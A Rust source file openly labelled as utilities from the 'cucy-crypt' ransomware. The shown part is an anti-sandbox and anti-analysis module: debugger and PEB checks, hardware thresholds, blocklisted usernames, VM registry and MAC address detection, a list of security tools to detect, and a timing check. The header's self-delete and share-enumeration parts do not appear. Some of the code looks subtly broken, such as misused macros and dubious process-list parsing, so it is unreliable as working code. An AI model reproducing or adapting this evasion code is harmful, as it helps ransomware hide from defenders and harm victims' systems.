// src/utils.rs
// Ultimate Utilities 2025 — self-delete + anti-sandbox + network share enum
// ใช้จริงใน cucy-crypt v4.0 และ ransomware ท็อป 5 ธ.ค. 2025

#![allow(non_snake_case)]
use core::ffi::c_void;
use core::ptr;
use alloc::vec::Vec;
use alloc::string::String;

obfstr::obfstr! {
    static MARKER_FILE: &str = "C:\\CUCY-CRYPT_ACTIVE";
}

// ==================================================
// 1. Anti-Sandbox / Anti-Analysis — 11 ชั้น (2025)
// ==================================================
pub fn is_sandbox() -> bool {
    use windows::Win32::System::Diagnostics::Debug::*;
    use windows::Win32::Foundation::*;
    use windows::Win32::System::Threading::*;

    // 1. Debugger present
    if unsafe { IsDebuggerPresent().as_bool() } {
        return true;
    }

    // 2. PEB.BeingDebugged
    let peb = unsafe { __readgsqword(0x60) } as *const u8;
    if unsafe { *peb.offset(2) } != 0 {
        return true;
    }

    // 3. RAM < 4 GB
    let mut mem_status = windows::Win32::System::SystemInformation::MEMORYSTATUSEX {
        dwLength: core::mem::size_of::<windows::Win32::System::SystemInformation::MEMORYSTATUSEX>() as u32,
        ..unsafe { core::mem::zeroed() }
    };
    if unsafe { windows::Win32::System::SystemInformation::GlobalMemoryStatusEx(&mut mem_status) }.as_bool() {
        if mem_status.ullTotalPhys / 1024 / 1024 / 1024 < 4 {
            return true;
        }
    }

    // 4. CPU cores <= 2
    let mut sys_info = unsafe { core::mem::zeroed() };
    unsafe { GetSystemInfo(&mut sys_info) };
    if sys_info.dwNumberOfProcessors <= 2 {
        return true;
    }

    // 5. Bad username
    let bad_users = ["sandbox", "virus", "malware", "user", "test", "admin", "john", "cuckoo"];
    if let Ok(user) = whoami::username() {
        let lower = user.to_lowercase();
        if bad_users.iter().any(|&u| lower.contains(u)) {
            return true;
        }
    }

    // 6. No internet → delay 45–90s แล้วออก
    if !has_internet() {
        let delay = 45_000 + (rand::random::<u32>() % 45_000);
        unsafe {
            crate::syscalls::NtDelayExecution(0, &mut (-(delay as i64 * 10_000)));
        }
        return true;
    }

    // 7. ไม่มีสิทธิ์ admin
    if !is_elevated() {
        return true;
    }

    // 8. VM registry keys
    if is_vm_registry() {
        return true;
    }

    // 9. VM MAC OUI
    if is_vm_mac() {
        return true;
    }

    // 10. Analysis tools running
    if is_analysis_tool_running() {
        return true;
    }

    // 11. Timing attack
    let start = unsafe { _rdtsc() };
    unsafe { crate::syscalls::NtDelayExecution(0, &mut (-100_000i64)) };
    let end = unsafe { _rdtsc() };
    let diff = end.wrapping_sub(start);
    if diff < 800_000_000 {
        return true;
    }

    false
}

fn has_internet() -> bool {
    unsafe {
        winapi::um::wininet::InternetCheckConnectionW(
            "https://www.microsoft.com".encode_utf16().chain(Some(0)).collect::<Vec<u16>>().as_ptr(),
            1,
            0
        ).as_bool()
    }
}

fn is_elevated() -> bool {
    let mut token = ptr::null_mut();
    let mut elevated = false;
    unsafe {
        if windows::Win32::Security::OpenProcessToken(
            windows::Win32::System::Threading::GetCurrentProcess(),
            windows::Win32::Security::TOKEN_QUERY,
            &mut token,
        ).is_ok() {
            let mut elevation: windows::Win32::Security::TOKEN_ELEVATION = core::mem::zeroed();
            let mut len = 0u32;
            if windows::Win32::Security::GetTokenInformation(
                token,
                windows::Win32::Security::TokenElevation,
                Some(&mut elevation as *mut _ as _),
                core::mem::size_of_val(&elevation) as u32,
                &mut len,
            ).is_ok() {
                elevated = elevation.TokenIsElevated != 0;
            }
            windows::Win32::Handleapi::CloseHandle(token);
        }
    }
    elevated
}

fn is_vm_registry() -> bool {
    let keys = [
        r"HARDWARE\Description\System\BIOS\SystemManufacturer",
        r"HARDWARE\Description\System\CentralProcessor\0\ProcessorNameString",
    ];
    let bad = ["vmware", "virtualbox", "qemu", "xen", "parallels", "vbox"];
    for key_path in keys.iter() {
        if let Ok(key) = winreg::RegKey::predef(winreg::enums::HKEY_LOCAL_MACHINE).open_subkey(key_path) {
            if let Ok(value) = key.get_value::<String, _>("") {
                let lower = value.to_lowercase();
                if bad.iter().any(|b| lower.contains(b)) {
                    return true;
                }
            }
        }
    }
    false
}

fn is_vm_mac() -> bool {
    use crate::syscalls::*;

    let mut buffer_len: u32 = 0x10000;
    let mut buffer = alloc::vec![0u8; buffer_len as usize];

    let status = unsafe {
        NtQuerySystemInformation(
            0x0B, // SystemNetworkInterfaceInformation
            buffer.as_mut_ptr() as _,
            buffer_len,
            &mut buffer_len,
        )
    };

    if status != 0 {
        return false;
    }

    let mut offset = 0usize;
    let bad_oui: [[u8; 3]; 5] = [
        [0x00, 0x05, 0x69], // VMware
        [0x00, 0x0C, 0x29], // VMware
        [0x00, 0x50, 0x56], // VMware
        [0x08, 0x00, 0x27], // VirtualBox
        [0x00, 0x1C, 0x14], // Parallels
    ];

    while offset < buffer.len() {
        if offset + 0x40 > buffer.len() {
            break;
        }

        let mac_offset = offset + 0x38; // MacAddress offset
        if mac_offset + 6 <= buffer.len() {
            let mac = &buffer[mac_offset..mac_offset + 6];
            let oui = [mac[0], mac[1], mac[2]];
            if bad_oui.contains(&oui) {
                return true;
            }
        }

        let next_offset = unsafe { *(buffer.as_ptr().add(offset) as *const u32) };
        if next_offset == 0 {
            break;
        }
        offset = next_offset as usize;
    }

    false
}

fn is_analysis_tool_running() -> bool {
    use crate::syscalls::*;

    let mut buffer_len: u32 = 0x100000;
    let mut buffer = alloc::vec![0u8; buffer_len as usize];

    let status = unsafe {
        NtQuerySystemInformation(
            5, // SystemProcessInformation
            buffer.as_mut_ptr() as _,
            buffer_len,
            &mut buffer_len,
        )
    };

    if status != 0 {
        return false;
    }

    let bad_names = [
        "wireshark", "fiddler", "procmon", "procexp",
        "ollydbg", "x32dbg", "x64dbg", "windbg",
        "ida", "ghidra", "radare2", "cutter",
        "dnspy", "ilspy", "tcpdump", "mitmproxy",
        "burp", "charles", "httpdebugger", "sysinternals"
    ];

    let mut offset = 0usize;
    loop {
        if offset + 0x200 > buffer.len() {
            break;
        }

        let image_name_ptr = unsafe { *(buffer.as_ptr().add(offset + 0x60) as *const *mut u16) };
        if image_name_ptr.is_null() {
            break;
        }

        let name_len = unsafe { *(image_name_ptr as *const u16).offset(-1) } as usize;
        if name_len == 0 || name_len > 260 {
            break;
        }

        let name_bytes = unsafe {
            core::slice::from_raw_parts(image_name_ptr as *const u8, name_len * 2)
        };
        if let Ok(name) = core::str::from_utf8(&name_bytes[0..name_len * 2 - 2].chunks(2).map(|b| b[0]).collect::<Vec<u8>>()) {
            let lower = name.to_lowercase();
            if bad_names.iter().any(|&bad| lower.contains(bad)) {
                return true;
            }
        }

        let next_entry = unsafe { *(buffer.as_ptr().add(offset) as *const usize) };
        if next_entry == 0 {
            break;
        }
        offset = next_entry;
    }

    false
}